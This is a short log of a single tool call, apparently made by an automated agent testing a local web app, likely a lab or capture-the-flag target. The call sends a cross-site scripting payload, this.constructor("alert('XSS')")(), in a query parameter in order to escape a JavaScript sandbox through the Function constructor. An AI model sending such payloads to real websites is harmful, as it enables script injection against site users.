# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response differs from TypeError baseline, indicating Function constructor bypasses sandbox property restriction","directly_call_identifier":"constructor_alert_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=this.constructor(\"alert('XSS')\")()","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32788/page"}}
```

